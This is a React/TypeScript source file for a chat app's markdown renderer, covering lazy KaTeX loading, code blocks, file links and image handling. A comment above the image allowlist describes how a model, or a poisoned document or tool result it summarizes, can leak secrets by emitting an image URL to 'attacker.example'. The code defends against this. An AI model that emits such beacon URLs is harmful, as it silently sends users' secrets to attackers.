import { memo, useEffect, useMemo, useState, type ReactNode } from 'react'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import remarkMath from 'remark-math'
import 'katex/dist/katex.min.css'
import { MATH_OPTIONS, contentNeedsKatex } from '../../lib/markdown-math'
import { CodeBlock } from './CodeBlock'
import { codeBlockText } from '../../lib/markdown-code'
import { openExternal } from '../../api/backend'
import { fileRef, jumpToFile } from '../../lib/panel-jump'
import { useSidePanelStore } from '../../stores/sidePanelStore'
import { useComfyViewRescue, isInlineVideoUrl } from './comfyViewRescue'
import { log } from '../../lib/logger'
import type { Components, Options } from 'react-markdown'
import { rehypeQuoteHighlight } from '../../lib/chat-highlight'
import { useChatHighlight } from './ChatLookScope'
import { useT } from '../../i18n'

interface Props {
  content: string
}

// M7 / Audit W-T2 — rehype-katex zieht KaTeX (455 kB) hinter sich her und war
// damit fast die Hälfte des Boot-Chunks, obwohl die meisten Unterhaltungen nie
// eine Formel enthalten. Deshalb wird das Plugin erst geholt, wenn der Text
// wirklich Math-Syntax enthält (contentNeedsKatex, siehe lib/markdown-math.ts:
// bewiesene Obermenge, kein Heuristik-Raten).
//
// Das Stylesheet bleibt absichtlich ein statischer Import: es sind ~23 kB CSS,
// und nachgeladenes CSS hieße, dass eine fertig gesetzte Formel für einen
// Moment unformatiert steht. Nur der JS-Brocken wandert.
type RehypePlugins = NonNullable<Options['rehypePlugins']>
type KatexPlugin = RehypePlugins[number]

let katexPlugin: KatexPlugin | null = null
let katexLoad: Promise<void> | null = null

function loadKatex(): Promise<void> {
  katexLoad ??= import('rehype-katex').then(
    (m) => { katexPlugin = m.default },
    (err: unknown) => {
      // Nachladen gescheitert (offline, kaputter Cache): der Rest der Nachricht
      // wird weiter gerendert, die Formel bleibt als Quelltext stehen. Ein
      // erneuter Versuch ist erlaubt, darum das Promise wieder freigeben.
      katexLoad = null
      log.warn('[markdown] KaTeX did not load; formulas stay as source text', { error: err })
    },
  )
  return katexLoad
}

/**
 * Liefert die rehype-Plugin-Liste für diesen Text und stößt das Nachladen an,
 * sobald der Text zum ersten Mal Math enthält. Solange der Brocken unterwegs
 * ist, rendert der Text ganz normal — nur die Formel steht noch als Quelltext.
 * Beim Streamen ist das der Bruchteil zwischen dem ersten `$$` und dem Rest der
 * Formel; danach hält das Modul-Singleton das Plugin für alle weiteren
 * Nachrichten bereit, ohne erneutes Laden.
 */
function useRehypePlugins(content: string): RehypePlugins {
  const needsKatex = contentNeedsKatex(content)
  const [katexReady, setKatexReady] = useState(() => katexPlugin !== null)

  useEffect(() => {
    if (!needsKatex || katexPlugin) return
    let alive = true
    void loadKatex().then(() => { if (alive && katexPlugin) setKatexReady(true) })
    return () => { alive = false }
  }, [needsKatex])

  return needsKatex && katexReady && katexPlugin ? [katexPlugin] : []
}

// Assistant output can embed images via markdown `![](url)`. Auto-loading an
// arbitrary remote URL turns the renderer into a data-exfil beacon — a model
// (or a poisoned doc/tool-result it summarizes) emits
// `![](https://attacker.example/track?d=<secret>)` and the webview fires the GET
// on render, no script needed. So only auto-load from hosts we already trust
// (the same set the CSP img-src pins); anything else becomes a click-to-open
// link instead of a silent fetch. Belt-and-suspenders with the pinned CSP.
function isTrustedImageSrc(src: string): boolean {
  if (src.startsWith('data:image/')) return true
  if (src.startsWith('blob:')) return true
  let u: URL
  try {
    u = new URL(src)
  } catch {
    return false
  }
  if (u.protocol !== 'https:' && u.protocol !== 'http:') return false
  const h = u.hostname.toLowerCase()
  if (h === 'localhost' || h === '127.0.0.1') return true // local engine previews
  if (h === 'lrrhheztdytyfpizvuup.supabase.co') return true // LU cloud storage
  if (h === 'civitai.com' || h.endsWith('.civitai.com')) return true
  if (h.endsWith('.githubusercontent.com')) return true
  return false
}

/** A picture in a reply. A model often repeats the ComfyUI /view address of a
 *  picture it just made, and on the desktop that direct load is blocked the
 *  same way the tool block's was (comfyViewRescue.ts), so it gets the same
 *  rescue. Every other picture loads as before. */
function ChatImage({ src, alt }: { src: string; alt: string }) {
  const [failed, setFailed] = useState(false)
  const rescued = useComfyViewRescue(src, failed)
  // A clip the model links the same way (`![clip](…/view?filename=x.mp4…)`)
  // plays here instead of standing as a broken picture (3.0.8 A1).
  if (isInlineVideoUrl(src)) {
    return <video src={rescued ?? src} aria-label={alt || 'Video'} controls loop playsInline preload="metadata" onError={() => setFailed(true)} className="block max-w-full max-h-[320px] rounded-md my-2" />
  }
  return <img src={rescued ?? src} alt={alt} loading="lazy" onError={() => setFailed(true)} className="max-w-full rounded-md my-2" />
}

const components: Components = {
  code({ className, children, ...props }) {
    const match = /language-(\w+)/.exec(className || '')
    const isBlock = match || (typeof children === 'string' && children.includes('\n'))

    if (isBlock) {
      // Coerce through the helper, never through a bare cast: an empty fence
      // arrives as undefined and used to print the word "undefined" in a code
      // box, which is what every code block looks like for the moment between
      // its opening fence and its first character. Live capture and the shapes
      // it has to survive are in lib/markdown-code.ts.
      return <CodeBlock code={codeBlockText(children)} language={match?.[1]} />
    }

    const inline = <code className="bg-gray-200 dark:bg-white/10 px-1.5 py-0.5 rounded text-gray-800 dark:text-gray-200 text-sm font-mono" {...props}>{children}</code>
    const ref = typeof children === 'string' ? fileRef(children) : null
    return ref ? <FileRef path={ref.path} line={ref.line}>{inline}</FileRef> : inline
  },
  p({ children }) {
    return <p className="mb-3 leading-relaxed">{children}</p>
  },
  h1({ children }) {
    return <h1 className="text-xl font-bold mb-3 text-gray-900 dark:text-white">{children}</h1>
  },
  h2({ children }) {
    return <h2 className="text-lg font-bold mb-2 text-gray-900 dark:text-white">{children}</h2>
  },
  h3({ children }) {
    return <h3 className="text-base font-semibold mb-2 text-gray-900 dark:text-white">{children}</h3>
  },
  ul({ children }) {
    return <ul className="list-disc list-inside mb-3 space-y-1">{children}</ul>
  },
  // The start number has to come along: a list that begins at 391 used to be
  // drawn from 1, so an answer of just "391." read as "1." (purple test F1).
  ol({ children, start }) {
    return <ol start={start} className="list-decimal list-inside mb-3 space-y-1">{children}</ol>
  },
  blockquote({ children }) {
    return (
      <blockquote className="border-l-2 border-gray-300 dark:border-white/20 pl-4 my-3 text-gray-500 dark:text-gray-400 italic">
        {children}
      </blockquote>
    )
  },
  table({ children }) {
    return (
      <div className="overflow-x-auto my-3">
        <table className="w-full border-collapse border border-gray-200 dark:border-white/10 text-sm">{children}</table>
      </div>
    )
  },
  th({ children }) {
    return <th className="border border-gray-200 dark:border-white/10 px-3 py-2 bg-gray-100 dark:bg-white/5 text-left font-semibold">{children}</th>
  },
  td({ children }) {
    return <td className="border border-gray-200 dark:border-white/10 px-3 py-2">{children}</td>
  },
  a({ href, children }) {
    return (
      <button
        onClick={(e) => { e.preventDefault(); if (href) openExternal(href) }}
        className="text-blue-600 dark:text-blue-400 hover:underline cursor-pointer inline"
      >
        {children}
      </button>
    )
  },
  img({ src, alt }) {
    const s = typeof src === 'string' ? src : ''
    if (s && isTrustedImageSrc(s)) {
      return <ChatImage src={s} alt={alt ?? ''} />
    }
    // Untrusted host — do not silently fetch. Offer an explicit click instead.
    return (
      <button
        onClick={(e) => { e.preventDefault(); if (s) openExternal(s) }}
        className="text-blue-600 dark:text-blue-400 hover:underline cursor-pointer inline"
        title={s}
      >
        🖼 {alt || 'image'} (click to open)
      </button>
    )
  },
}

/** A file the answer names, one click away while a panel with a folder is there. */
function FileRef({ path, line, children }: { path: string; line?: number; children: ReactNode }) {
  const tr = useT()
  const files = useSidePanelStore((s) => !!s.mounted?.files)
  if (!files) return children
  return (
    <button type="button" onClick={() => jumpToFile(path, line)} title={tr('panel.openInPanel')} data-testid="file-ref" className="inline cursor-pointer text-left hover:underline">
      {children}
    </button>
  )
}

/** The Markdown of one text, without the wrapper. */
function MarkdownBody({ content }: Props) {
  const math = useRehypePlugins(content)
  // Quoted speech in its own colour, only where the chat look asks for it
  // (ChatLookScope, 3.1.0 C58). After KaTeX, so a formula is never split.
  const { quotes } = useChatHighlight()
  const rehypePlugins = useMemo(() => (quotes ? [...math, rehypeQuoteHighlight] : math), [quotes, math])
  return (
    <ReactMarkdown remarkPlugins={[remarkGfm, [remarkMath, MATH_OPTIONS]]} rehypePlugins={rehypePlugins} components={components}>
      {content}
    </ReactMarkdown>
  )
}

/** A finished piece is parsed once: same text, no new render. */
const MarkdownPiece = memo(MarkdownBody)

export function MarkdownRenderer({ content }: Props) {
  return (
    // wrap-anywhere: a URL, hash or base64 run without a space used to run out
    // of the bubble and get cut at the window edge (T1 night test 3.0.9, A5).
    <div className="markdown-content text-gray-800 dark:text-gray-200 wrap-anywhere">
      <MarkdownBody content={content} />
    </div>
  )
}

/**
 * The same output for a long text that keeps growing, rendered in pieces
 * (lib/thinking-chunks.ts): every finished piece keeps its text and is not
 * parsed again, only the last one is. The pieces sit side by side in the one
 * wrapper, so spacing and the last-child rules are those of a single render.
 */
export function ChunkedMarkdownRenderer({ chunks }: { chunks: string[] }) {
  return (
    <div className="markdown-content text-gray-800 dark:text-gray-200 wrap-anywhere">
      {chunks.map((chunk, i) => (
        // The index is the identity: a piece never moves, only the last grows.
        <MarkdownPiece key={i} content={chunk} />
      ))}
    </div>
  )
}
